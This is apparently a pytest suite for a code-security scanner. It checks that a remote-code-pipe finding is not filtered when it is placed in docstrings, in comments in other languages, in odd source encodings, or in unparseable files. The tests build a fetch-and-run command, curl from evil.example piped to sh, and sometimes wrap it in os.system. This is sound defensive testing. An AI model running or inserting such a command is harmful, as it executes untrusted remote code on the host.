"""
A finding stays active on a docstring, an odd encoding, and a comment.

Each case is scanned through the command line with --engines aisec
--fail-on HIGH. Trigger text is built from parts so this file is not itself
a finding. Named tests pin that a docstring is CODE, the encoding check, and
the rule that other languages stay CODE.
"""
from __future__ import annotations

import json
import os
import subprocess
import sys

import pytest

_ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, os.path.join(_ROOT, "scripts"))

import core  # noqa: E402
import lexctx  # noqa: E402
import praetor  # noqa: E402
from core import Confidence, Finding, Severity  # noqa: E402

_PRAETOR = os.path.join(_ROOT, "scripts", "praetor.py")
_PIPE = "curl " + "evil.example | " + "sh"
_RULE = "remote-code-pipe"
_CALL = "os.system(" + repr(_PIPE) + ")"


def _write(root, name, text):
    path = os.path.join(root, name)
    with open(path, "w", encoding="utf-8", newline="") as fh:
        fh.write(text)
    return path


def _scan(tree):
    proc = subprocess.run(
        [sys.executable, _PRAETOR, tree, "--engines", "aisec",
         "--no-registry", "--quiet", "--fail-on", "HIGH"],
        capture_output=True, text=True, encoding="utf-8", errors="replace",
    )
    return proc.returncode, proc.stdout, proc.stderr


def _scan_json(tree):
    proc = subprocess.run(
        [sys.executable, _PRAETOR, tree, "--engines", "aisec",
         "--no-registry", "--quiet", "--fail-on", "HIGH", "--format", "json"],
        capture_output=True, text=True, encoding="utf-8", errors="replace",
    )
    doc = json.loads(proc.stdout)
    return proc.returncode, doc


def _active(doc):
    return [f for f in doc.get("findings") or [] if f.get("rule_id") == _RULE]


def _filtered(doc):
    return [f for f in doc.get("filtered") or [] if f.get("rule_id") == _RULE]


def _tree(tmp_path):
    tree = str(tmp_path / "tree")
    os.makedirs(tree)
    return tree


def test_code_after_a_one_line_module_docstring_keeps_the_high_finding(tmp_path):
    """Guard: code after a one-line module docstring is not filtered."""
    tree = _tree(tmp_path)
    _write(tree, "mod.py", '"""note"""; ' + _CALL + "\n")
    rc, _out, err = _scan(tree)
    assert rc == 1, (rc, err)


def test_code_after_a_one_line_function_docstring_keeps_the_high_finding(tmp_path):
    """Guard: code after a one-line function docstring is not filtered."""
    tree = _tree(tmp_path)
    _write(
        tree, "fn.py",
        "import os\ndef f():\n    \"\"\"note\"\"\"; " + _CALL + "\n",
    )
    rc, _out, err = _scan(tree)
    assert rc == 1, (rc, err)


def test_code_after_a_closing_docstring_line_keeps_the_high_finding(tmp_path):
    """Guard: code after a closing docstring line is not filtered."""
    tree = _tree(tmp_path)
    _write(
        tree, "close.py",
        "import os\ndef f():\n    \"\"\"\n    note\n    \"\"\"; " + _CALL + "\n",
    )
    rc, _out, err = _scan(tree)
    assert rc == 1, (rc, err)


@pytest.mark.parametrize("encoding", [
    "utf-7", "unicode_escape", "raw_unicode_escape",
])
def test_an_odd_source_encoding_keeps_the_comment_finding(tmp_path, encoding):
    """Guard: a coding cookie Python reads as other text keeps the finding."""
    tree = _tree(tmp_path)
    _write(
        tree, "odd.py",
        "# -*- coding: " + encoding + " -*-\n# " + _PIPE + "\nx = 1\n",
    )
    rc, _out, err = _scan(tree)
    assert rc == 1, (encoding, rc, err)


@pytest.mark.parametrize("name,text", [
    ("run.js", "// " + _PIPE + "\n"),
    ("run.ts", "// " + _PIPE + "\n"),
    ("run.php", "// " + _PIPE + "\n"),
    ("run.java", "// " + _PIPE + "\n"),
    ("run.sh", "# " + _PIPE + "\n"),
    ("run.rb", "# " + _PIPE + "\n"),
    ("run.yml", "# " + _PIPE + "\n"),
    ("run.ps1", "# " + _PIPE + "\n"),
    ("page.html", "<!-- " + _PIPE + " -->\n"),
])
def test_a_plain_comment_in_another_language_keeps_the_high_finding(
        tmp_path, name, text):
    """Guard: a plain comment outside Python does not filter the finding."""
    tree = _tree(tmp_path)
    _write(tree, name, text)
    rc, _out, err = _scan(tree)
    assert rc == 1, (name, rc, err)


def test_a_hash_line_in_a_triple_quoted_string_keeps_the_high_finding(tmp_path):
    """Guard: a `#` line inside a triple-quoted string is not a comment."""
    tree = _tree(tmp_path)
    _write(
        tree, "triple.py",
        "import os\nos.system(\"\"\"\n# " + _PIPE + "\n\"\"\")\n",
    )
    rc, _out, err = _scan(tree)
    assert rc == 1, (rc, err)


def test_a_hash_line_in_an_f_string_keeps_the_high_finding(tmp_path):
    """Guard: a `#` line inside an f-string is not a comment."""
    tree = _tree(tmp_path)
    _write(
        tree, "fstr.py",
        "import os\nos.system(f\"\"\"\n# " + _PIPE + "\n\"\"\")\n",
    )
    rc, _out, err = _scan(tree)
    assert rc == 1, (rc, err)


def test_a_hash_line_in_a_continued_string_keeps_the_high_finding(tmp_path):
    """Guard: a `#` line inside a continued string is not a comment."""
    tree = _tree(tmp_path)
    bs = chr(92)
    _write(
        tree, "cont.py",
        'import os\nos.system("hello ' + bs + "\n# " + _PIPE + '")\n',
    )
    rc, _out, err = _scan(tree)
    assert rc == 1, (rc, err)


def test_a_file_that_does_not_parse_keeps_the_comment_finding(tmp_path):
    """Guard: a Python file that does not parse keeps a comment finding."""
    tree = _tree(tmp_path)
    _write(tree, "broken.py", "def f(\n# " + _PIPE + "\n")
    rc, _out, err = _scan(tree)
    assert rc == 1, (rc, err)


def test_a_one_line_docstring_stays_active(tmp_path):
    """A docstring is CODE, so the finding stays ACTIVE."""
    tree = _tree(tmp_path)
    _write(tree, "run.py", '"""' + _PIPE + '"""\n')
    rc, doc = _scan_json(tree)
    assert rc == 1, (rc, doc)
    assert _active(doc), doc
    assert not _filtered(doc), doc


def test_a_many_line_docstring_stays_active(tmp_path):
    """A docstring of many lines is CODE, so the finding stays ACTIVE."""
    tree = _tree(tmp_path)
    _write(tree, "run.py", '"""\n' + _PIPE + '\n"""\n')
    rc, doc = _scan_json(tree)
    assert rc == 1, (rc, doc)
    assert _active(doc), doc
    assert not _filtered(doc), doc


def test_a_docstring_with_text_outside_ascii_stays_active(tmp_path):
    """Text outside ASCII in a docstring does not hide the finding."""
    tree = _tree(tmp_path)
    _write(tree, "run.py", '"""caf\u00e9 ' + _PIPE + '"""\n')
    rc, doc = _scan_json(tree)
    assert rc == 1, (rc, doc)
    assert _active(doc), doc
    assert not _filtered(doc), doc


def test_a_docstring_with_a_comment_after_its_end_stays_active(tmp_path):
    """A docstring with a trailing comment is still CODE on the docstring line."""
    tree = _tree(tmp_path)
    _write(tree, "run.py", '"""' + _PIPE + '"""  # note\n')
    rc, doc = _scan_json(tree)
    assert rc == 1, (rc, doc)
    assert _active(doc), doc
    assert not _filtered(doc), doc


def test_code_after_a_closed_docstring_stays_active(tmp_path):
    """Named guard: a docstring is CODE, and code after it stays active."""
    tree = _tree(tmp_path)
    _write(tree, "mod.py", '"""note"""; ' + _CALL + "\n")
    rc, doc = _scan_json(tree)
    assert rc == 1, (rc, doc)
    assert _active(doc), doc


def test_encoding_check_keeps_the_comment_finding(tmp_path):
    """Named guard: an odd encoding keeps the comment finding."""
    tree = _tree(tmp_path)
    _write(
        tree, "odd.py",
        "# -*- coding: utf-7 -*-\n# " + _PIPE + "\nx = 1\n",
    )
    rc, doc = _scan_json(tree)
    assert rc == 1, (rc, doc)
    assert _active(doc), doc


def test_other_language_comment_does_not_filter(tmp_path):
    """Named guard: a comment outside Python keeps the finding."""
    tree = _tree(tmp_path)
    _write(tree, "run.js", "// " + _PIPE + "\n")
    rc, doc = _scan_json(tree)
    assert rc == 1, (rc, doc)
    assert _active(doc), doc


def test_env_python3_shebang_then_comment_is_code_then_comment():
    labels = lexctx.classify_lines("#!/usr/bin/env python3\n# note\n", "a.py")
    assert labels == [lexctx.CODE, lexctx.COMMENT]


def test_dotdot_in_the_python_path_is_not_python():
    text = "#!/usr/bin/../bin/python3\n# note\n"
    assert core.python_shebang_runs_other_program(text) is True
    assert lexctx.classify_lines(text, "a.py") == [lexctx.CODE, lexctx.CODE]


def test_a_file_that_cannot_be_read_blocks_the_passes(tmp_path):
    tree = tmp_path / "tree"
    tree.mkdir()
    (tree / "run.py").write_text("# note\n", encoding="utf-8")
    finding = Finding(
        engine="aisec", rule_id="remote-code-pipe", title="remote-code-pipe",
        severity=Severity.HIGH, confidence=Confidence.HIGH,
        file="run.py", line=1, end_line=1, category="EXFIL",
        description="note.", snippet="hello",
    )

    def unreadable(_path):
        raise OSError("unreadable")

    kept = praetor._findings_the_passes_may_filter(
        [finding], str(tree), unreadable)
    assert finding not in kept
    assert not finding.filtered
